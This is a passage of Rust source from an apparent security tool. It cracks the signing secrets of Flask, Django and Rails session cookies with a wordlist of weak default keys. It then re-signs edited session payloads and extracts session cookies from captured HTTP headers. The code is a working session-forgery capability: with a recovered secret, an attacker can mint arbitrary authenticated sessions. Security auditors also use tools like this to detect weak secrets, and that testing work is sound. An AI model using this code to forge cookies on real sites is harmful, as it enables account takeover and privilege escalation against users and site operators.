                    secret: secret.to_string(),
                    recipe: recipe.clone(),
                    tried,
                });
            }
        }
    }
    Err(format!(
        "no secret in the wordlist signed this cookie ({tried} tried)"
    ))
}

// ---- re-signing ------------------------------------------------------------

/// Compact a JSON string so a hand-edited, pretty-printed session signs to a
/// stable cookie.
fn compact(payload: &str) -> Result<String, String> {
    Ok(json::parse(payload)?.to_string())
}

/// Re-sign a session payload. `timestamp` is Unix seconds (Flask and Django
/// carry one; reuse the captured cookie's so the result is as fresh as the
/// original). The extension has no clock, so the caller supplies it.
pub fn sign(
    framework: Framework,
    payload: &str,
    secret: &str,
    timestamp: u64,
    recipe: &Recipe,
) -> Result<String, String> {
    let payload_c = compact(payload)?;
    match framework {
        Framework::Flask => {
            let payload_b64 = b64url_encode(payload_c.as_bytes());
            // Minimal big-endian timestamp bytes, as itsdangerous encodes it.
            let ts_b64 = b64url_encode(&minimal_be(timestamp));
            let signed_value = format!("{payload_b64}.{ts_b64}");
            let key = flask_key(secret.as_bytes(), recipe.digest);
            let mac = hmac(recipe.digest, &key, signed_value.as_bytes());
            Ok(format!("{signed_value}.{}", b64url_encode(&mac)))
        }
        Framework::Django => {
            let data = b64url_encode(payload_c.as_bytes());
            let ts = base62_encode(timestamp);
            let signed_value = format!("{data}:{ts}");
            let key = django_key(secret.as_bytes(), &recipe.django_salt, recipe.digest);
            let mac = hmac(recipe.digest, &key, signed_value.as_bytes());
            Ok(format!("{signed_value}:{}", b64url_encode(&mac)))
        }
        Framework::RailsSigned => {
            let data = b64_std_encode(payload_c.as_bytes());
            let key = rails_key(secret.as_bytes(), recipe.rails_pbkdf2);
            let mac = hmac(recipe.digest, &key, data.as_bytes());
            Ok(format!("{data}--{}", hex(&mac)))
        }
        Framework::RailsEncrypted => {
            Err("cannot re-sign an encrypted Rails cookie without AES".to_string())
        }
        Framework::Unknown => Err("choose a framework to sign for".to_string()),
    }
}

fn minimal_be(n: u64) -> Vec<u8> {
    if n == 0 {
        return vec![0];
    }
    let full = n.to_be_bytes();
    let first = full.iter().position(|&b| b != 0).unwrap_or(7);
    full[first..].to_vec()
}

// ---- finding a cookie in a request head ------------------------------------

/// Common signed-session cookie names. `sessionid` is Django's; `session`
/// Flask's; a Rails app's cookie is usually `_<app>_session`.
fn is_session_name(name: &str) -> bool {
    let n = name.trim().to_ascii_lowercase();
    n == "session"
        || n == "sessionid"
        || n == "session_id"
        || (n.starts_with('_') && n.ends_with("_session"))
        || n.ends_with("session")
}

/// Find a likely signed session cookie in a request or response head and
/// return its (name, value). Scans `Cookie:` and `Set-Cookie:` headers, and
/// returns the first value a framework recognises.
pub fn cookie_from_head(head: &str) -> Option<(String, String)> {
    let mut fallback: Option<(String, String)> = None;
    for line in head.split('\n') {
        let line = line.trim_end_matches('\r');
        let Some(colon) = line.find(':') else {
            continue;
        };
        let (name, value) = line.split_at(colon);
        let value = value[1..].trim();
        let name = name.trim();
        if name.eq_ignore_ascii_case("cookie") {
            for pair in value.split(';') {
                if let Some((k, v)) = pair.split_once('=') {
                    consider(k.trim(), v.trim(), &mut fallback);
                    if let Some(found) = recognised(k.trim(), v.trim()) {
                        return Some(found);
                    }
                }
            }
        } else if name.eq_ignore_ascii_case("set-cookie") {
            // The first `name=value` before the attributes.
            let pair = value.split(';').next().unwrap_or(value);
            if let Some((k, v)) = pair.split_once('=') {
                consider(k.trim(), v.trim(), &mut fallback);
                if let Some(found) = recognised(k.trim(), v.trim()) {
                    return Some(found);
                }
            }
        }
    }
    fallback
}

fn recognised(name: &str, value: &str) -> Option<(String, String)> {
    if value.is_empty() {
        return None;
    }
    if detect(value) != Framework::Unknown {
        Some((name.to_string(), value.to_string()))
    } else {
        None
    }
}

fn consider(name: &str, value: &str, fallback: &mut Option<(String, String)>) {
    if fallback.is_none() && !value.is_empty() && is_session_name(name) {
        *fallback = Some((name.to_string(), value.to_string()));
    }
}

/// A short list of weak signing keys worth trying before a real wordlist:
/// framework quick-start defaults and the usual placeholders.
pub const DEFAULT_WORDLIST: &[&str] = &[
    "secret",
    "secret-key",
    "secretkey",
    "secret_key",
    "SECRET_KEY",
    "changeme",
    "change-me",
    "password",
    "dev",
    "development",
    "dev-secret-key",
    "test",
    "testing",
    "default",
    "your-secret-key",
    "your_secret_key",
    "super-secret",
    "supersecret",
    "flask",
    "django",
    "rails",
    "key",
    "mykey",
    "changethis",
    "please-change-me",
    "insecure",
    "s3cr3t",
    "admin",
    "root",
    "123456",
    "qwerty",
    "CHANGE_ME",
    "not-so-secret",
    "topsecret",
    "secret123",
];

#[cfg(test)]
mod tests;
